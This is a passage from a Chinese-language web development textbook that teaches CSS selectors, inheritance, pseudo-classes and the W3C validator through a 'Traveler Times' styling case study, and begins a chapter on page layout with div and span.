<p>Hello, how are you? I am fine, thanks.</p>
<ul>
<li>A list with one item</li>
</ul>
</body>
```

```css
body {
text-decoration: underline;
}
p {
background-color: yellow;
}
ul {
font-style: italic;
}
```

![](img/b9238616310716971170a44e5b96fc70_88_0.png)

## 示例 3.32 带有继承的样式

有时，当多个样式规则应用于同一元素时，它们会发生冲突。例如，在示例 3.33 中，**body** 样式规则指定青色背景，但 **p** 规则指定黄色背景。当两个样式规则冲突时，CSS 会应用优先级规则来决定使用哪个样式。CSS 优先级的一般经验法则是，对于给定元素，更具体或更匹配的选择器“获胜”。在示例中，段落将使用 **p** 样式，但其他元素将使用默认的青色背景。我们将在下一章更详细地讨论冲突样式和复杂样式规则。

```html
<body>
<h4>Heading</h4>
<p>
Hello, how are you?
I am fine, thanks.
</p>
</body>
```

```css
body {
background-color: cyan;
text-decoration: underline;
}
p {
background-color: yellow;
font-style: italic;
}
```

![](img/b9238616310716971170a44e5b96fc70_89_0.png)

## 示例 3.33 冲突的样式

有可能拥有两个选择器完全相同的样式规则。如果在 HTML 文档中链接到多个 CSS 文件，这种情况经常发生。在这种情况下，最后一条规则获胜。例如，如果你的 HTML 文档链接到一个将所有 h2 元素设置为红色的 style.css 文件，并且你的 HTML 文档还链接到一个将所有 h2 元素设置为蓝色的 style2.css 文件，那么 style2.css 中的蓝色规则将被使用，因为它会被浏览器最后加载。如果在同一个 CSS 文件中有多个规则针对同一元素，情况也是如此；最后一条规则获胜。

```css
h2 { color: red; }
h2 { color: blue; } /* overrides the previous color setting */
```

### 3.3.2 ID 和 ID 选择器

我们已经了解了如何将 CSS 样式应用于特定元素的所有出现。为了实现复杂布局，我们需要将样式应用于特定的单个元素，例如单个标题或段落。上一章中提到的一种方法是将 style 属性附加到元素上。但是，不建议这样做，因为它会用本应放在单独文件中的样式信息使 HTML 代码变得杂乱。但是，有一种更好的方法可以达到相同的效果。

**ID 选择器**
仅应用于页面中具有给定 ID 的特定元素的 CSS 规则。

任何 HTML 元素都可以赋予一个名为 id 的属性以唯一标识它。你用于 id 的值由你决定，但它必须以字母开头，后跟字母、数字、连字符、下划线、冒号和句点（不允许空格）。文档中的每个 id 必须是唯一的；两个元素不能使用相同的 id。

可以创建仅应用于页面中具有特定 id 的单个元素的 CSS 规则。此类规则使用 ID 选择器，其中包含一个井号（#），后跟要选择的 id。ID 选择器的一般语法如示例 3.34 所示。

## 示例 3.34 ID 选择器语法模板

```css
#id {
  property: value;
  ...
  property: value;
}
```

## 示例 3.35 斜体 ID 选择器

```html
<h2 id="europe">Europe</h2>
```

```css
#europe {
  font-style: italic;
}
```

## 链接到页面的各个部分

大多数链接是从一个页面指向另一个页面，但也可以合法地有一个链接从页面的一部分指向同一页面的另一部分。你可能在长页面上见过这种情况，页面顶部有链接，单击后会导致浏览器向下滚动到页面的后面部分。

要链接到页面的某个部分，首先通过在元素上放置 id 属性来标记该部分。然后创建一个指向该 id 的链接。此类链接的语法是写入页面的 URL，后跟井号（#），然后是感兴趣的 id。如果你要链接到当前页面中的某个 id，可以简单地写出井号和 id。示例 3.36 演示了链接到 id 为 europe 的元素。如果用户单击该链接，浏览器将滚动到该标题。

```html
<p>
Traveling to <a href="#europe">Europe</a> is fun... but it ain't cheap!
</p>
```

前往欧洲很有趣……但可不便宜！

## 示例 3.36 链接到目标锚点

### 3.3.3 类和类选择器

假设你想将相同的样式应用于页面中十几个不同的段落，但不是每个段落。id 属性在这里不是一个好选择。id 必须是唯一标识符；两个元素不能具有相同的 id 值。我们可以为这十几个段落中的每个段落分配自己的 id，并通过逗号将样式应用于所有段落，但这会很麻烦。

幸运的是，还有另一种专门用于此类情况的 HTML 属性。class 属性是你可以附加到任何 HTML 元素的标识符。多个元素可以具有相同的 class 值。可以创建针对类的 CSS 规则，这将把样式应用于具有该类的所有元素。此类规则使用类选择器，其中包含一个点号，后跟要选择的类。

**类选择器**
仅应用于页面中具有给定类的特定元素的 CSS 规则。





示例 3.38 的代码声明了类，以便可以对它们应用相应的样式。请注意，没有 class 属性的第一段和第三段在输出中不会获得任何样式。

```
.class {
    property: value;
    property: value;
    ...
    property: value;
}
```

### 示例 3.37 类选择器的语法模板

```
<p>first paragraph</p>
<p class="urgent">second paragraph</p>
<p>third paragraph</p>
<p class="urgent">fourth paragraph</p>
<p class="new">fifth paragraph</p>
```

```
.urgent {
    color: red;
}
.new {
    background-color: yellow;
}
```

第一段
第二段
第三段
第四段
第五段

### 示例 3.38 类选择器

HTML 元素可以通过空格分隔来指定多个类。适用于任何一个类的所有样式规则都将应用于该元素。（如果多个规则为同一属性定义了值，将使用 CSS 文件中写得最晚的规则中的值。）示例 3.39 通过在示例 3.38 的代码中添加第六段并为其应用两个类来演示这一点。

```
<p class="urgent new">sixth paragraph</p>
```

第六段

### 示例 3.39 多个类

CSS 规则在点号和类名前指定标签名也是合法的。这将仅将样式应用于带有给定类的所有具有该标签名的元素。例如，示例 3.41 中的 CSS 规则将应用于所有带有 class urgent 的 h2 标题，但不应用于任何其他元素，无论它们是否具有 class urgent。

```
tagname.class {
  property: value;
  ...
}
```

### 示例 3.40 标签/类选择器的语法模板

```
h2.urgent {
  text-align: center;
}
```

### 示例 3.41 标签/类选择器

一些 Web 程序员难以记住 id 和 class 中哪个在 CSS 选择器中使用井号 #，哪个使用点号。我们使用一种助记法来帮助记忆这一点。我们的学生在学习 CSS 之前就学过 Java；编译 Java 程序会生成一个 .class（“点类”）文件。因此我们告诉他们记住“点类”，因为这里点号也与 class 关联。

你为 ID 和 class 命名的名称大多由你决定，但有些名称比其他名称更好。许多程序员命名不佳，根据他们希望内容呈现的样子来选择名称。示例包括 redtext、boldheading、centered 和 bigfont。这些是不好的名称，因为它们关注外观而非内容的含义。如果 Web 设计师更改了外观，例如将 redtext 项目改为蓝色，这些名称就不合理了。

> 不要做新手
> 为你的 ID 和 class 赋予语义化名称

相反，应关注内容的语义和含义。文本为什么是红色？如果文本是红色以提醒用户注意重要警告，则应将类命名为 warning。biggerfont 显示的是什么文本？如果 biggerfont 用于强调，也许你应该直接使用 em HTML 标签，然后为 em 标签设置较大的非斜体字体。语义化名称对设计页面的人以及以后阅读它并试图理解其内容的人更有帮助。

## 3.3.4 伪类选择器

CSS 伪类是一种特殊的选择器，仅在特定条件下定位元素，通常基于该元素的状态。例如，使用伪类选择器，你可以仅将样式应用于已被点击的链接，或表格中每隔一行的行，或仅应用于当前位于鼠标光标下方的元素，等等。

伪类选择器以冒号开头，后跟其名称。某些伪类在伪类名称后的括号中提供附加信息。伪类可以单独编写，在这种情况下它适用于所有元素，也可以由任何其他选择器前置，在这种情况下它仅适用于该选择器定位的特定元素。示例 3.42 显示了一般语法。

> 伪类选择器
> 以冒号 (:) 开头且仅在特定条件下应用于特定元素的 CSS 规则。

```
selector: pseudoclassname {
  property: value;
  ...
}

selector: pseudoclassname(parameters) {
  property: value;
  ...
}
```

### 示例 3.42 伪类选择器的语法模板

| CSS 伪类 | 描述 |
| :--- | :--- |
| :visited, :link | 之前已被点击或未被点击的链接 |
| :active | 用户正在与之交互的元素（例如，鼠标在元素上按下时） |
| :checked | 当前被选中的复选框 |
| :enabled, :disabled | 屏幕上当前启用或禁用的元素 |
| :focus | 当前具有用户输入焦点的元素 |
| :hover | 鼠标指针位于其上方的元素 |
| :nth-child(expr), :nth-of-type(expr), :first-child, :last-child, | 定位给定元素的特定子元素 |
| :not(selector) | 所有 *不* 匹配给定 CSS 选择器的元素 |
| ::first-letter | 元素内文本中的第一个非空格字符 |
| ::first-line | 元素内文本的第一行 |

如果单独编写伪类选择器，它适用于所有元素，但可以由元素、类或 id 前置。伪类的常见用法是当用户将鼠标悬停在链接上时以不同颜色或样式突出显示链接。示例 3.43 展示了这种技术。请注意，伪类前面有一个 a 以指示它仅应应用于链接（a 元素）。如果不做此更改，当用户将鼠标移到页面上方时，页面上的每个元素都会变成青色和斜体。

```
a:hover {
    background-color: cyan;
    font-style: italic;
}
```

这是一个链接；点击它！

这是一个链接；点击它！

### 示例 3.43 悬停时高亮显示的链接

CSS3 包含一个名为 nth-child 的有用新伪类，允许你将样式应用于列表、表格或页面其他区域中的每隔第二个或第三个元素。在此伪类出现之前，Web 开发者被迫手动将样式应用于每隔第二个或第三个子元素，或使用 Web 服务器上的代码以编程方式应用它。:nth-child 伪类后跟一组包含表示要定位哪些子元素的表达式的括号。表达式可以是单词 odd 或 even，分别从第一个或第二个元素开始选择交替元素。示例 3.44 演示了使用此伪类来突出显示列表中交替项目的方法，这种技术有时称为“斑马条纹”。

```
<ul>
<li>Monday</li> <li>Tuesday</li> <li>Wednesday</li> <li>Thursday</li>
<li>Friday</li> <li>Saturday</li> <li>Sunday</li>
</ul>
```

```
li:nth-child(odd) {
    background-color: gray;
    font-weight: bold;
}
```

![](img/b9238616310716971170a44e5b96fc70_94_0.png)

### 示例 3.44 使用 nth-child 伪类实现“斑马条纹”

传递给 nth-child 的表达式也可以是 an+b 形式的数学表达式，表示应从第 b 个元素开始定位每隔 ath 个元素。示例 3.45 使用表达式从第一个元素开始选择列表中每隔第三个元素。

```
li:nth-child(3n+1) {
    background-color: gray;
    font-weight: bold;
}
```

![](img/b9238616310716971170a44e5b96fc70_94_1.png)

### 示例 3.45 使用带有复杂表达式的 nth-child 伪类

:first-child 和 :last-child 伪类是缩写形式，用于仅选择页面特定部分中的第一个或最后一个元素。:nth-of-type 伪类与 :nth-child 非常相似，区别在于它仅针对彼此具有相同元素类型的子元素。如果我们的选择器已经将我们限制为一种元素类型（如示例中使用的 li 选择器），则这两个伪类之间没有区别。请注意，:nth-child 及其相关伪类都是 CSS3 中引入的新属性，在旧浏览器中可能无法正确显示。

## 3.3.5 W3C CSS 验证器

因为当 CSS 不正确时，浏览器不会显示任何错误消息，因此很难判断你的 CSS 代码是否有效。有时你会在页面上看到不寻常或不正确的外观，这会提醒你样式中存在问题，但其他错误则更为微妙。

W3C 为 CSS 提供了一项验证服务，你可以使用它来确保 CSS 语法正确。W3C CSS 验证器位于 http://jigsaw.w3.org/css-validator/，是一个检查你的 CSS 代码以确保其符合官方 W3C 规范的网站。

如果你的网页可以在互联网上访问，另一种将代码发送到验证器的方法是在你创建的任何页面上添加一个链接，单击该链接将在该页面上运行 W3C CSS 验证器。此链接应指向 http://jigsaw.w3.org/css-validator/check/referer。许多文档为其 CSS 验证器链接使用标准 W3C 图像，如示例 3.46 所示。




```html
<a href="http://jigsaw.w3.org/css-validator/check/referer">
<img src="http://jigsaw.w3.org/css-validator/images/vcss"
alt="Validate CSS" width="88" height="31" /></a>
```

![](img/b9238616310716971170a44e5b96fc70_95_0.png)

### 示例 3.46 W3C CSS 验证器按钮

我们在许多教材网页的底部放置了验证器链接，以表示对标准合规网站的支持。（希望我们的页面不包含任何错误！）

### 自我检查

- 10. 什么 CSS 会导致无序列表和有序列表具有蓝色文本和黑色背景？

- 11. 对于以下每种情况，使用类还是 ID 更好：

  - a) 您想要为代表公司使命声明的一个段落设置样式。

  - b) 几组列表项很重要，因此它们应该以红色显示。

  - c) 页面上的所有 h2 标题都应该有下划线。

- 12. 下面每个元素将使用什么颜色（前景和背景）？

```
<body>
<p>I'm a paragraph; what color am I?</p>
<div class="central">
<p>I'm another paragraph; what color am I?</p>
<ul>
<li id="item">I'm a list item; what color am I?</li>
</ul>
</div>
</body>
```

```
body {
background-color: yellow;
color: blue;
}
p { color: red; }
.central, .item { color: green; }
#item {
background-color: cyan;
}
```

- 13. 以下 CSS 文件有什么问题？

```
<!--- This CSS file defines the important styles
for my page. Author: Billy Bob Thornton --->
body {
background-color: green;
}
// Overrides the background color from the body
p {
background-color: yellow;
}
```

- 14. 以下 CSS 代码有什么问题？

```
.redtext {
    color: red;
}
#yellowbg {
    background-color: yellow;
}
```

- 15. 以下每个网站的 CSS 代码是否有效？如果无效，每个有多少个错误？

  - a) wikipedia.org
  - b) imdb.com
  - c) amazon.com

- 16. 以下 CSS 代码有四个微妙的错误。使用 W3C CSS 验证器找出它们。

```
p {
    text-align: justify;
    text-decoration: underlined;
    text-indent: 5em;
}
strong {
    text-decoration: blinking;
}
```

## 3.4 案例研究：旅行者时报

在本教材中，我们将定期探讨更大的“案例研究”示例，将前面章节教授的概念结合起来。我们将提出一个问题，并逐步介绍创建网页以解决该问题的步骤。目标是将您最近阅读的概念应用于解决更大、更有趣的问题。并非每个章节后面都会跟随案例研究，因为有时等到下一章结束时才能制作出更有趣的示例，以此类推。

既然您已经学习了创建和设置页面样式的 HTML 和 CSS 基础知识，让我们构建一个名为“旅行者时报”的页面，这是一个关于作者 Jessica 前往各国旅行的博客。我们在 HTML 章节中展示过此类页面的一些代码，但它不完整且没有 CSS。现在让我们重现图 3.2 中所示的外观，该外观使用了各种颜色、字体和其他样式。

![](img/b9238616310716971170a44e5b96fc70_97_0.png)

图 3.2 旅行者时报所需页面外观

让我们想出一种逐步解决此问题的策略。以下操作顺序应该有助于我们创建所需的页面外观：

- 1. 查看页面内容并创建 HTML 代码以在语义上表示该内容。
- 2. 将页面链接到我们将逐步创建的 CSS 文件。
- 3. 逐个向 CSS 文件添加样式，调整字体、颜色和对齐方式等样式。

### 3.4.1 HTML 内容

要开始页面，我们需要编写 HTML 代码来表示页面内容。正如我们在 HTML 章节中所学，每个页面都包含 head 和 body。我们将创建 head 部分并提供一些带有页面信息的 meta 标签，如示例 3.47 所示。

```
<!DOCTYPE html>
<html>
<head>
<title>Traveler Times</title>
<meta charset="utf-8" />
<meta name="description" content="Page of Jessica's many travels." />
</head>
...
```

### 示例 3.47 HTML 页面标题

页面上的文本位于段落（p）中，我们将使用 h1 和 h2 来表示页面上的标题。带有链接（a）的项目符号列表（ul, li）以及编号列表（ol）。我们将小心地为 é 和 € 等字符添加 HTML 实体。示例 3.48 显示了部分代码。

```
<h1>Traveler Times Newspaper</h1>
<h2>Latin America</h2>
<h3>Puerto Escondido: Sun, Surf, and Sand</h3>
```

```
<p>A surfer ... &iexcl;Qu&eacute; onda! <br />
<img src="images/surfer.jpg" width="292" height="193" alt="Surfer" /></p>
```

```
<ul>
<li><a href="http://www.tikalpark.com/tikalhotels.htm">Tikal
National Park</a></li>
<li><a href="http://www.passplanet.com/Guatemala/el_remate.htm">
El Remate</a> (~30km away): Hotels or hostels.</li>
<li><a href="http://wikitravel.org/en/Flores_(Guatemala)">
Flores</a> (~50km away): Hotels or hostels.</li>
</ul>
```

```
<h3>Drunk in Dublin</h3>
<p>Throwin' back pints with the locals in Dublin this past summer
made me really appreciate the pub culture. The top three bars in
Dublin for <q>craic</q> (i.e. good fun) in order of preference are:</p>
```

```
<ol>
<li>Davy Byrne's</li>
<li>Kehoe's</li>
</ol>
```

```
<p>The price of a pint of beer is about &#8364;5. Although I
would recommend the cider (around &#8364;8 a pint).</p>
```

### 示例 3.48 旅行者时报页面代码 traveler.html（部分）

此 HTML 代码是一个良好的开端；页面包含适当的内容，但尚未设置样式。图 3.3 显示了目前为止的页面，内容完整但没有 CSS 样式。

旅行者时报

拉丁美洲

Puerto Escondido：阳光、冲浪与沙滩

Puerto Escondido 以拥有世界上最好的冲浪海滩之一 Playa Zicatela 而闻名。它有一个美丽的黄色沙滩和巨大的世界级冲浪浪（但如果您去游泳，请小心……水流非常强劲！）。

以下是 Puerto Escondido 冲浪者的照片。¡Que onda!

![](img/b9238616310716971170a44e5b96fc70_99_0.png)

Tikal：危地马拉丛林中的玛雅遗迹

Tikal 是玛雅文明古代废墟城市中最大的一个。这是一个非常棒、神奇的地方。如果您去 Tikal，您有三种主要住宿选择：

- Tikal National Park：更高级的酒店。
- El Remate（约 30 公里外）：酒店或旅馆。
- Flores（约 50 公里外）：酒店或旅馆。

欧洲

Drunk in Dublin

去年夏天在都柏林与当地人一起喝啤酒，让我真正欣赏到了酒吧文化。按我的偏好顺序，都柏林最好的三家“craic”（即好玩）酒吧是：

- 1. Davy Byrne's
- 2. Kehoe's
- 3. Long Hall

一品脱啤酒的价格大约是 €5。虽然我会推荐苹果酒（大约 €8 一品脱）。

图 3.3 浏览器中旅行者时报页面外观

既然我们已完成页面的内容，让我们通过向页面添加 CSS 来正确设置样式，使其看起来更出色。请注意，在编写 HTML 代码时，我们并没有太担心页面的外观。所需外观应完全可以通过编写 CSS 代码来实现，而无需更改 HTML 的任何实质内容。

### 3.4.2 字体和颜色

在进行 CSS 时，一个好的目标是：我们不应该为了设置样式而彻底更改页面的 HTML 内容。如果我们选择了能够正确表示内容语义和含义的标签，我们只需要添加 CSS 规则来定位这些标签。不过，我们需要对 HTML 做一些更改，因此让我们在本节中检查这些更改。首先，我们将在页面的 head 部分添加一个 link 标签，以引入名为 traveler.css 的样式表：

```
<link href="traveler.css" type="text/css" rel="stylesheet" />
```

现在让我们看看所需外观中使用的字体和颜色。使用的主要字体是一种名为 Verdana 的常见字体，大小为 12pt。由于 Mac 可能没有此字体，因此对于这些机器，我们将回退到 Mac 字体 Geneva。如果这两种字体都不可用，我们应该回退到系统上可用的任何 sans-serif 字体。要将此样式应用于整个页面，我们可以使用以下 CSS 规则：

```
body {
    font-family: "Verdana", "Geneva", sans-serif;
    font-size: 12pt;
}
```

页面的大部分文本是黑色的，背景是白色，但这些是大多数用户的默认值，因此我们不需要显式指定这些颜色。

页面上的几个项目使用颜色。一级标题具有黑色背景和白色文本。一级标题比平时更大，显示为 2em 大小。二级和三级标题使用 #336699 的蓝色背景和白色文本。您可能想知道如何让背景颜色延伸到标题后面页面的左边缘和右边缘。但您不需要做任何特殊操作即可实现这一点；只需设置标题的背景即可达到所需效果。请注意，我们将 h2 和 h3 分组到下面的单个规则中，以防止冗余：

```
h1 {
    background-color: black;
    color: white;
    font-size: 2em;
}
```

```
h2, h3 {
    background-color: #336699;
    color: white;
}
```

页面上的链接以粗体和 #151B54 的海军蓝颜色绘制。项目符号列表和编号列表具有 #cccccc 的浅灰色背景。以下规则表示这些样式，再次使用单个规则来选择有序（ol）和无序（ul）列表：

```
a {
    color: #151B54;
    font-weight: bold;
}
ol, ul {
    background-color: #cccccc;
}
```

我们尚未处理的唯一剩余字体样式是最后一段中的斜体文本。让我们暂时把它放一边，稍后再处理。




### 3.4.3 文本和列表

还有几个关于文本的微妙属性我们尚未处理。注意所有段落的文本如何充满每一行。这是一种两端对齐的文本排列方式。我们可以通过将段落的 text-align 属性设置为 justify 来实现这种效果。还要注意段落首行开头有一点（2em）的缩进。这是通过 text-indent 属性实现的。以下样式以所需方式格式化段落：

```
p {
text-align: justify;
text-indent: 2em;
}
```

一级标题是居中的，这不是默认外观。我们可以通过在 h1 标签上将 text-align 设置为 center 来实现这一点。

```
h1 {
background-color: black;
color: white;
font-size: 2em;
text-align: center;
}
```

页面上的链接不应有下划线。默认情况下会给它们加下划线。要更改这一点，我们可以将链接的 text-decoration 属性设置为 none。

```
a {
color: #151854;
font-weight: bold;
text-decoration: none;
}
```

页面上的有序列表使用大写罗马数字。可以通过将其 list-style-type 属性设置为 upper-roman 来实现。请注意，我们不能将此添加到现有的有序列表规则中，因为该规则也针对无序列表。因此，我们将创建另一条仅针对 ol 标签并设置其列表样式类型的规则。

```
ol {
list-style-type: upper-roman;
}
```

### 3.4.4 使用 ID 和类定位元素

页面上只剩下两个需要修复的地方。第一是关于啤酒和苹果酒的最后一段应该是斜体。第二是包含图片的段落应该居中。对于斜体段落，你可能会想回到 HTML 中，将该段落的文本放入 em 标签，因为 em 默认显示为斜体。这样可以产生正确的外观，但在语义上并不理想。并不是说段落内容需要强调，否则我们一开始就会把它放在 em 标签中；我们只是想要斜体字体。我们建议相反地，给该段落一个 id 元素，并使用合适的 CSS 规则来定位该 ID。HTML 中段落的开头必须更改为：

```
<p id="dublinbeer">The price of a pint of beer is about &#8364;5.
Although I would recommend the cider (around &#8364;8 a pint).</p>
```

仅针对该段落并将其斜体化的 CSS 规则如下：

```
#dublinbeer {
  font-style: italic;
}
```

第二个未解决的问题，即居中的图形，可以用类似的方法解决。但这里我们不使用 id，而是使用 class。如果网站增长并展示更多关于杰西卡各种旅行的故事，页面上可能会有更多图形，我们可能希望全部将它们居中。当我们想要可能定位多个元素时，class 比 ID 好得多。我们不太可能有另一个啤酒信息段落，所以在那里使用 ID 也没问题。对 HTML 的以下更改在带有图形图像的段落上设置了一个 class：

```
<p class="figure">
  Here is a picture of a surfer at Puerto Escondido...
  &iexcl;&iquest;beacute; ondal <br /> <img src=".../images/surfer.jpg"
  width="292" height="193" alt="Surfer" /> </p>
```

我们在周围的段落上设置 class，而不是图片或其中的文本，因为块级元素是可以设置文本对齐方式的元素类型。以下规则定位带有 figure class 的元素并将它们居中：

```
.figure {
  text-align: center;
}
```

### 3.4.5 最终文件内容

在前面各部分的所有更改之后，我们最终得到一个 HTML 文件和一个 CSS 文件。经过稍作修改的新版 traveler.html 如示例 3.49 所示。只需对页面内容进行最小修改即可对其进行样式设置，这是良好风格的标志。为了便于样式设置而添加额外的 HTML 标签，通常意味着你一开始就选择了错误的标签，或者你正在选择一种糟糕的方式来尝试对页面进行样式设置。

完整的 traveler.css 文件如示例 3.50 所示。文件包含一个头部注释，这始终是一种良好的做法。我们不会对每个单独的规则进行注释，除了我们选择对包含 class 或 ID 的规则进行注释，以说明正在定位哪些元素，从而提高清晰度。规则（以及每个规则中的属性）按字母顺序列出，这是可选的，但也是一种良好的做法，以便你可以在较大的 CSS 文件中更快地找到规则。

```
<!DOCTYPE html>
<html>
<head>
<title>Traveler Times</title>
<meta charset="utf-8" />
<meta name="description" content="Page of Jessica's many travels." />
<link href="traveler.css" type="text/css" rel="stylesheet" />
</head>
<body>
<h1>Traveler Times Newspaper</h1>
<h2>Latin America</h2>
<h3>Puerto Escondido: Sun, Surf, and Sand</h3>
<p>Puerto Escondido is known for one of the world's best surfing beaches, Playa Zicatela. It has a beautiful yellow sand beach and huge world-class surfing waves (but be careful if you go swimming...the current is <em>very</em> strong!).</p>
<p class="figure">
Here is a picture of a surfer at Puerto Escondido...
<img src="images/surfer.jpg" width="200" height="120" alt="Surfing" />
width="292" height="193" alt="Surfer" />
</p>
<h3>Tikal: Mayan Ruins in the Guatemalan Jungle</h3>
<p>Tikal is the largest of the ancient ruined cities of the Mayan civilization. It is a really awesome, magical place. If you go to Tikal, you have three main lodging options:</p>
<ul>
<li><a href="http://www.tikalpark.com/tikalhotels.htm">Tikal National Park</a></li>
<li><a href="http://www.passplanet.com/Guatemala/el_remate.htm">El Remate</a> (~30km away): Hotels or hostels.</li>
<li><a href="http://wikitravel.org/en/Flores_(Guatemala)">Flores</a> (~50km away): Hotels or hostels.</li>
</ul>
<h2>Europe</h2>
<h3>Drunk in Dublin</h3>
<p>Thrown back pints with the locals in Dublin this past summer made me really appreciate the pub culture. The top three bars in Dublin for good <q>craic</q> (i.e. good fun) in order of my preference are:</p>
<ol>
<li>Davy Byrne's</li>
<li>Kehoe's</li>
<li>Long Hall</li>
</ol>
<p id="dublinbeer">The price of a pint of beer is about &#8364;5. Although I would recommend the cider (around &#8364;8 a pint).</p>
</body>
</html>
```

```
/* Traveler Times style sheet, by Jessica Miller */

a {
    color: #151854;
    font-weight: bold;
    text-decoration: none;
}

body {
    font-family: "Verdana", "Geneva", sans-serif;
    font-size: 12pt;
}

/* a particular paragraph with information about beer prices */
#dublinbeer {
    font-style: italic;
}

/* paragraphs that contain figure images in them */
.figure {
    text-align: center;
}

h1 {
    background-color: black;
    color: white;
    font-size: 1.8em;
    text-align: center;
}

h2, h3 {
    background-color: #336699;
    color: white;
}

ol {
    list-style-type: upper-roman;
}

ol, ul {
    background-color: #cccccc;
}

p {
    text-align: justify;
    text-indent: 2em;
}
```

## 章节摘要

- 层叠样式表（CSS）是描述网页外观或呈现的语言。CSS 文档由选择 HTML 元素并向其应用样式的规则组成。
- 最常见的 CSS 属性之一用于颜色、字体和其他文本属性。
- CSS 代码可以放在 HTML 页面内，但更好的做法是将其分离到 .css 文件中。
- 许多应用于元素的样式也适用于其内部的元素；这称为继承。
- 当两个或多个冲突的样式规则应用于同一元素时，优先级和特异性规则决定哪条规则“获胜”。
- HTML id 属性可用于唯一标识特定单个元素以进行样式设置。class 属性可用于标识一组元素以进行样式设置。
- W3C CSS 验证器可让你检查 CSS 代码的语法。

## 参考文献

- W3 所有 CSS 属性列表：http://www.w3.org/TR/CSS21/propidx.html
- W3 CSS 规范：http://www.w3.org/TR/CSS/
- W3C CSS 验证器：http://jigsaw.w3.org/css-validator/
- 维基百科，CSS：http://en.wikipedia.org/wiki/Cascading_Style_Sheets
- 各操作系统的字体：http://www.apadellel.com/web-fonts
- W3Schools CSS 颜色名称：http://www.w3schools.com/css/css_colors.asp
- HTML 颜色代码表：http://html-color-codes.com/ http://www.december.com/html/spec/colorhex.html





# 第 4 章 页面布局

![](img/b9238616310716971170a44e5b96fc70_106_0.png)

在本章中，我们将学习更多 HTML 和 CSS，重点是自定义网页布局。自定义布局让我们能够打破浏览器有些乏味的默认模式，即每个块级元素都出现在上一个元素之后。

网页布局的核心是一组统称为 CSS 盒模型的 CSS 规则和属性。了解盒模型将使我们能够更改元素的大小和位置以及它们之间的间隙和外边距。

我们还将学习“浮动”元素，它们会定位在页面的左侧或右侧边缘。另一个有用的布局工具是绝对定位和固定定位，它们允许你将元素放在页面上任何你喜欢的位置。

在学习布局和盒模型之前，我们首先需要学习更多 CSS 和 HTML，以便为特定元素赋予识别标签并将元素分组。这将使我们能够选择特定元素或元素组，从而可以将布局样式精确应用到页面所需的部分。

- 章节大纲
- 4.1 样式化页面区域
- 4.1.1 页面区域（div 等）
- 4.1.2 文本跨度（span）
- 4.1.3 CSS 上下文选择器
- 4.2 布局简介
- 4.2.1 CSS 盒模型
- 4.2.2 默认样式
- 4.2.3 使用 Firebug 查找问题
- 4.3 浮动元素
- 4.3.1 float 属性
- 4.3.2 clear 属性
- 4.3.3 使浮动元素适配
- 4.3.4 多列布局
- 4.4 大小和定位
- 4.4.1 宽度和高度
- 4.4.2 定位
- 4.4.3 Z 索引
- 4.4.4 元素可见性
- 4.5 案例研究：终极飞盘
- 4.5.1 页面区域和通用样式
- 4.5.2 图像、标题和列表样式
- 4.5.3 页面布局
- 4.5.4 最终文件内容

## 4.1 样式化页面区域

让我们考虑为我们和朋友组建的终极飞盘俱乐部制作网站的任务。该网站将包含即将到来的比赛的公告、关于终极飞盘的新闻文章以及指向其他各种有用终极飞盘网站的链接。

页面有各个部分，沿页面的左侧、中心和右侧组织成列。有些内容包含我们希望环绕在各种文本周围的图像。页面所需的外观如图 4.1 所示。

![](img/b9238616310716971170a44e5b96fc70_108_0.png)

图 4.1 终极飞盘网页，所需外观

要实现这样的布局，我们需要能够将页面内容分组为主要部分，并为每个部分应用样式。在我们的页面中，这些部分是主中央公告、左侧的新闻项目和右侧的频道。绘制页面部分的粗略草图可能会有所帮助。图 4.2 显示了这些部分的粗略草图。

在创建终极飞盘网站之前，我们需要再学习一些 HTML 和 CSS。我们将学习表示页面部分的新 HTML 标签以及如何编写更精确的 CSS 选择器用于样式设置。

![](img/b9238616310716971170a44e5b96fc70_108_1.png)

图 4.2 飞盘页面布局部分（粗略草图）

### 4.1.1 页面区域（div 等）

| 元素 | div |
|---|---|
| 描述 | 页面的一部分（块） |
| 语法 | `<div>`<br>`content`<br>`</div>` |

HTML 有两个对布局非常有用的元素。其中一个是 `div`，一个块级元素，表示页面的主要部分或区域。另一个是 `span`，一个内联元素，表示一段有意义的文本。这些元素不像 `ul` 或 `a` 这样的元素那样具有特定的含义；它们主要存在是为了作为 CSS 规则的目标。你可以通过将页面区域包装在 `span` 中（如果它是页面的一小段内联部分）或 `div` 中（如果它是包含一个或多个块级元素的大区域）来为该区域应用样式，然后对该 `span` 或 `div` 应用 CSS 样式。

`div` 元素是一个块级元素，表示页面的一个部分或区域。当我们编写终极飞盘页面时，可以将每个主要部分的段落、标题和其他内容组包装在 `div` 中。默认情况下，`div` 没有屏幕外观，但如果我们为它指定 `class` 或 `id`，就可以将 CSS 样式应用于它及其内容作为一个组。即使我们不想对页面部分应用任何样式，使用 `div` 仍然是个好主意，因为从概念上讲，它为页面内容的组织添加了一些语义信息。示例 4.1 演示了一个 `div`。

```html
<div id="main">
<h1>Marty's Ultimate Page</h1>
<p>blah blah blah... welcome to my ultimate page!</p>

<h2>Annual Members Meeting</h2>
<p>
The Annual Members Meeting of the Ultimate Players Association
will take place on Sunday, January 20, ...
</p>
</div>

#main {
  background-color: #ddffdd;
  font: 12pt "Tahoma", "Arial", sans-serif;
}
```

![](img/b9238616310716971170a44e5b96fc70_109_0.png)

示例 4.1 带 div 的页面区域

### 页面区域的 HTML5 标签

HTML5 引入了几个新标签，它们基本上与 div 服务于相同的目的，即它们没有默认外观，只是为了标记页面的主要部分。这些新标签比用带有各种 id 的大量 div 填充页面更具描述性。表 4.1 列出了相关的新标签。

| article | aside | figure | footer |
|---|---|---|---|
| header | nav | section | |

表 4.1 页面区域和布局的新 HTML5 标签

新标签的理念是，它们比带有 id 和 class 属性的 div 更具语义性和描述性。图 4.3 显示了一个带有和不带有这些新标签的页面示例图。本教科书中的大多数示例将继续使用 div，但在其他标签证明有用的某些情况下也会使用它们。

![](img/b9238616310716971170a44e5b96fc70_110_0.png)

图 4.3 经典 HTML 和 HTML5 中的页面布局

### 4.1.2 文本跨度（span）

| 元素 | span |
|---|---|
| 描述 | 内容的简短区域（内联） |
| 语法 | `<span>content</span>` |

当我们有一段短的内联文本想要应用样式，但现有的 HTML 元素在语义上都不合适时，可以将文本包装在 span 中。与 div 类似，span 默认没有屏幕外观，但我们可以对其应用 CSS 样式。

例如，请注意每个公告的第一个单词使用较大的字体。我们可以通过将这些第一个单词包装在 spans 中，然后对它们应用字体样式来实现此效果。

